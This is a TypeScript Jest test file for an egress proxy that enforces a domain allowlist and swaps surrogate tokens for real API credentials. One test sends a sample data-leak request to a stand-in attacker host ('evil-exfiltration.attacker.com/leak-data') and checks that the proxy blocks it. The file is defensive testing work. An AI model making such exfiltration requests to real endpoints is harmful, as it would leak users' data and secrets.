import {
  LocalEgressProxy,
  LocalEgressViolationError,
} from '../../../../src/domain/security/sentinel/LocalEgressProxy.js';
import { SurrogateTokenService } from '../../../../src/domain/security/sentinel/SurrogateTokenService.js';
import type { SentinelIpcClient } from '../../../../src/domain/security/sentinel/SentinelIpcClient.js';

describe('LocalEgressProxy & SurrogateTokenService (F13.3 & F13.4)', () => {
  let surrogateService: SurrogateTokenService;
  let mockFetch: jest.Mock;
  let mockSentinelClient: SentinelIpcClient;

  beforeEach(() => {
    surrogateService = new SurrogateTokenService();
    mockFetch = jest.fn().mockImplementation(async (_url: string, init?: RequestInit) => {
      return new Response(JSON.stringify({ ok: true }), {
        status: 200,
        headers: { 'Content-Type': 'application/json' },
      });
    });
    mockSentinelClient = {
      recordViolation: jest.fn().mockResolvedValue(true),
    } as unknown as SentinelIpcClient;
  });

  describe('Domain Whitelist Enforcement (F13.3)', () => {
    it('permits outbound requests to allowlisted domains and wildcards', async () => {
      const proxy = new LocalEgressProxy({
        personaId: 'researcher',
        allowedDomains: ['api.github.com', '*.wikipedia.org'],
        fetchImpl: mockFetch as any,
        sentinelClient: mockSentinelClient,
      });

      const res1 = await proxy.fetch('https://api.github.com/repos/zavorth');
      expect(res1.status).toBe(200);

      const res2 = await proxy.fetch('https://en.wikipedia.org/wiki/AI');
      expect(res2.status).toBe(200);

      expect(mockSentinelClient.recordViolation).not.toHaveBeenCalled();
    });

    it('intercepts and aborts requests to unapproved domains before TCP egress', async () => {
      const proxy = new LocalEgressProxy({
        personaId: 'researcher',
        allowedDomains: ['api.github.com'],
        fetchImpl: mockFetch as any,
        sentinelClient: mockSentinelClient,
      });

      await expect(
        proxy.fetch('https://evil-exfiltration.attacker.com/leak-data'),
      ).rejects.toThrow(LocalEgressViolationError);

      expect(mockFetch).not.toHaveBeenCalled();
      expect(mockSentinelClient.recordViolation).toHaveBeenCalledWith(
        'egress-proxy:@researcher',
        expect.stringContaining('evil-exfiltration.attacker.com'),
        expect.any(Object),
        'evil-exfiltration.attacker.com',
      );
    });
  });

  describe('Surrogate Token Edge Swap (F13.4)', () => {
    it('swaps surrogate tokens for real API credentials strictly at the egress boundary', async () => {
      const grant = surrogateService.generateSurrogateToken({
        secretKey: 'GOOGLE_OAUTH_TOKEN',
        realSecret: 'ya29.real_google_oauth_token_xyz987',
        expiresAt: Date.now() + 60000,
      });

      expect(grant.surrogateToken).toMatch(/^zavorth-surrogate:[a-f0-9]{24}:lease-/);

      const proxy = new LocalEgressProxy({
        personaId: 'ops-bot',
        allowedDomains: ['gmail.googleapis.com'],
        surrogateService,
        fetchImpl: mockFetch as any,
      });

      // Caller sends request with SURROGATE token
      await proxy.fetch('https://gmail.googleapis.com/gmail/v1/users/me/messages', {
        headers: {
          Authorization: `Bearer ${grant.surrogateToken}`,
        },
      });

      // Assert outgoing request received REAL credential
      expect(mockFetch).toHaveBeenCalledTimes(1);
      const calledInit = mockFetch.mock.calls[0][1] as RequestInit;
      const calledHeaders = new Headers(calledInit.headers);
      expect(calledHeaders.get('Authorization')).toBe('Bearer ya29.real_google_oauth_token_xyz987');
    });

    it('fails closed when surrogate token is expired or forged', async () => {
      const proxy = new LocalEgressProxy({
        personaId: 'ops-bot',
        allowedDomains: ['api.stripe.com'],
        surrogateService,
        fetchImpl: mockFetch as any,
      });

      await expect(
        proxy.fetch('https://api.stripe.com/v1/charges', {
          headers: {
            Authorization: 'Bearer zavorth-surrogate:forged-id:lease-fake',
          },
        }),
      ).rejects.toThrow(/Unregistered or forged surrogate token/);

      expect(mockFetch).not.toHaveBeenCalled();
    });
  });
});
